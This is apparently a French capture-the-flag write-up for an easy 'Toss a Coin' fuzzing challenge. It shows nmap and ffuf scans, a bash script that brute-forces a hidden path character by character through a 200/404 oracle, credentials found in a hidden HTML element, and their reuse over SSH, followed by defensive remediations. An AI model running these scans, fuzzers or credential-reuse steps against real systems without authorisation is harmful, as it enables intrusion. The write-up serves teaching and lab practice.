# Toss a Coin

- **Catégorie :** fuzzing
- **Difficulté :** easy (936 pts)
- **Cible :** `10.10.0.11` (the_continent)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  HTTP "Toss a coin to your witcher" (SSH + Apache)
  └─> fuzzing de répertoires (ffuf)  →  /t (indice paroles) + /img (jaskier2.jpg non liée)
        └─> /t : "Do you know the lyrics?"  →  chemin construit lettre par lettre
              └─> fuzzing caractère par caractère du refrain (bonne lettre = 200, mauvaise = 404)
                    └─> chemin complet du refrain  →  page finale avec <p> caché (display:none)
                          └─> creds : jaskier : YouHaveTheMostIncredibleNeckItsLikeASexyGoose
                                └─> réutilisation des creds sur SSH  →  cat user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Fuzzing web de répertoires (ffuf)
- Analyse d'indice / OSINT thématique (paroles de *Toss a Coin to Your Witcher*)
- Fuzzing d'un chemin **caractère par caractère** (path construit par segments, oracle 200/404)
- Revue de code source HTML (élément caché en `display:none`)
- Réutilisation de credentials (web → SSH)

## Outils utilisés

`nmap`, `ffuf`, `curl`, `bash`, `ssh`, `cat`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -T4 10.10.0.11
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-title: Toss a coin to your witcher
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Analyse :** deux services exposés (SSH, HTTP). Le titre de la page - *« Toss a coin to your witcher »* - renvoie directement à la chanson culte de Jaskier (The Witcher). Vu la catégorie **fuzzing**, l'entrée passera par le web ; SSH servira de second palier une fois des identifiants récupérés.

---

## 2. Fuzzing web - découverte des répertoires

```bash
ffuf -u http://10.10.0.11/FUZZ \
     -w SecLists/Discovery/Web-Content/raft-medium-directories.txt -fc 404
```

```
img              [Status: 301, Size: 346, ...]
t                [Status: 301, Size: 344, ...]
server-status    [Status: 403, Size: 315, ...]
```

**Analyse :** deux répertoires intéressants.

- **`/img`** : listing autorisé, contient `jaskier.jpg` **et** `jaskier2.jpg` (cette dernière n'est pas liée sur la page d'accueil → suspecte, mais s'avérera n'être qu'un habillage).
- **`/t`** : point d'entrée du challenge.

```bash
curl -s http://10.10.0.11/t/
```

```html
<p>"Do you know the lyrics? this one is pretty famous!"</p>
```

**L'indice est explicite :** *les paroles* de la chanson sont la clé. Le nom du répertoire `/t` correspond à la **première lettre** de *« Toss »*.

---

## 3. Le cœur du fuzzing - construction du chemin lettre par lettre

Le mécanisme : **chaque caractère des paroles est un sous-répertoire**. On part de `/t`, puis `/t/o`, `/t/o/s`, `/t/o/s/s`… Une lettre conforme aux paroles renvoie **200/301**, une lettre erronée renvoie **404**. Le site se comporte donc comme un **oracle** : il valide le chemin caractère par caractère.

Les espaces sont remplacés par des underscores (`_`). Le refrain visé :

```
Toss a coin to your Witcher, oh, Valley of Plenty
```

### 3.1 Vérification manuelle

```bash
curl -s "http://10.10.0.11/t/o/s/s/_/a/_/c/o/i/n/_/t/o/_/y/o/u/r/_/w/i/t/c/h/e/r/_/o"
```

Chaque bonne lettre prolonge le chemin ; dès qu'on ajoute une lettre absente des paroles → *page not found*.

### 3.2 Automatisation (fuzzing glouton)

Plutôt que deviner la ponctuation exacte (`oh` vs `o`, virgules, sauts de ligne), on laisse un script tester **chaque caractère** à chaque position et garder celui qui ne renvoie pas 404 :

```bash
#!/bin/bash
BASE="http://10.10.0.11/t"
CHARSET="abcdefghijklmnopqrstuvwxyz0123456789_"
path="/o"                       # on démarre après le "t" du répertoire

while true; do
  found=""
  for (( i=0; i<${#CHARSET}; i++ )); do
    c="${CHARSET:$i:1}"
    code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE$path/$c")
    if [ "$code" != "404" ]; then
      path="$path/$c"; found="$c"
      echo "[+] $c  ($code)  ->  $BASE$path"
      break
    fi
  done
  [ -z "$found" ] && { echo "[!] Fin du chemin : $BASE$path"; break; }
done
```

**Explication :** c'est l'essence du challenge de fuzzing - un **oracle booléen** (200 vs 404) que l'on interroge caractère par caractère pour reconstituer un secret sans le connaître à l'avance. Le script gère seul les ambiguïtés de ponctuation.

### 3.3 Chemin final

Le refrain complet donne l'URL :

```
http://10.10.0.11/t/o/s/s/_/a/_/c/o/i/n/_/t/o/_/y/o/u/r/_/w/i/t/c/h/e/r/_/o/h/_/v/a/l/l/e/y/_/o/f/_/p/l/e/n/t/y/
```

soit, en clair : `toss_a_coin_to_your_witcher_oh_valley_of_plenty`.

---

## 4. Page finale - credentials cachés

```bash
curl -s "http://10.10.0.11/t/o/s/s/.../p/l/e/n/t/y/"
```

```html
<body>
    <p>"So you DO know the lyrics. Well, good for you!"</p>
    <img src="/img/jaskier2.jpg" style="height: 40rem;">
    <p style="display: none;">jaskier:YouHaveTheMostIncredibleNeckItsLikeASexyGoose</p>
</body>
```

**Analyse :** un `<p style="display: none;">` - invisible dans le navigateur mais présent dans le source - expose une paire **user:password**. C'est un rappel classique : `display:none` cache l'élément à l'affichage, **pas** au code source.

**Identifiants obtenus :** `jaskier : YouHaveTheMostIncredibleNeckItsLikeASexyGoose`

---

## 5. Réutilisation des credentials - accès SSH

```bash
ssh jaskier@10.10.0.11       # YouHaveTheMostIncredibleNeckItsLikeASexyGoose
```

```
Linux the_continent 6.8.0-136-generic ...
jaskier@the_continent:~$
```

**Accès obtenu.** Les identifiants récupérés côté web sont directement valables sur SSH.

---

## 6. Récupération du flag

```bash
jaskier@the_continent:~$ ls
```

```
toss-a-coin.py  user.txt
```

```bash
jaskier@the_continent:~$ cat user.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

> Note : un fichier `toss-a-coin.py` traîne dans le home - piste probable pour l'escalade de privilèges (root.txt) d'un éventuel challenge #2.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais stocker de secret dans le HTML** : `display:none` (ou une couleur de texte identique au fond) n'est pas une protection - tout secret envoyé au client est lisible dans le source. Les credentials ne doivent jamais transiter dans une page.
- **Ne pas se reposer sur un chemin « secret » comme mécanisme d'auth** : un endpoint dont la validité se teste caractère par caractère est un oracle exploitable par force brute. La sécurité par l'obscurité ne protège rien.
- **Uniformiser les réponses / limiter le débit** : renvoyer des codes distincts (200 vs 404) selon la validité d'un préfixe fuite l'information. Rate-limiting et réponses constantes réduisent le fuzzing.
- **Ne pas réutiliser un mot de passe** entre services : le même secret ouvre la page web et le compte SSH.
- **Désactiver le listing de répertoires Apache** (`Options -Indexes`) : `/img` exposait des fichiers non liés (`jaskier2.jpg`) et facilite l'énumération.
